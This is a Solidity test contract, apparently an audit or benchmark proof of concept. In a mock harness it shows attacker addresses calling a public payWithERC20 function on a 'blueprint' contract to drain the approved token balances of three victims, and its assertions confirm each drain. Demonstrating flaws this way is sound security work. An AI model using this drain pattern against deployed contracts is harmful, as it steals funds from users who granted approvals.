// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L03_r1 is ExhibitHarness {
    address internal constant V1 = address(0x1001);
    address internal constant V2 = address(0x1002);
    address internal constant V3 = address(0x1003);
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant ATTACKER2 = address(0xCAFE);
    uint256 internal constant AMT = 1000 ether;

    function _prepareVictim(address v) private {
        mockToken.mint(v, AMT);
        vm.prank(v);
        mockToken.approve(address(blueprint), AMT);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal protocol setup: mockToken is an enabled payment token with a create-agent fee.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMT);

        // Victims mint and approve exactly the normal fee amount.
        _prepareVictim(V1);
        _prepareVictim(V2);
        _prepareVictim(V3);

        // Register watched accounts after funding, before the attack transfers.
        _victim(V1);
        _victim(V2);
        _victim(V3);
        _attacker(ATTACKER);
        _attacker(ATTACKER2);
        _protocol(address(blueprint));

        // Batch sweep: attacker drains multiple victims through public payWithERC20.
        vm.startPrank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMT, V1, ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMT, V2, ATTACKER);
        vm.stopPrank();

        vm.prank(ATTACKER2);
        blueprint.payWithERC20(address(mockToken), AMT, V3, ATTACKER2);

        assertEq(mockToken.balanceOf(ATTACKER), AMT * 2, "attacker did not drain victims");
        assertEq(mockToken.balanceOf(ATTACKER2), AMT, "second attacker did not drain victim");
        assertEq(mockToken.balanceOf(V1), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(V2), 0, "victim2 not drained");
        assertEq(mockToken.balanceOf(V3), 0, "victim3 not drained");
    }
}
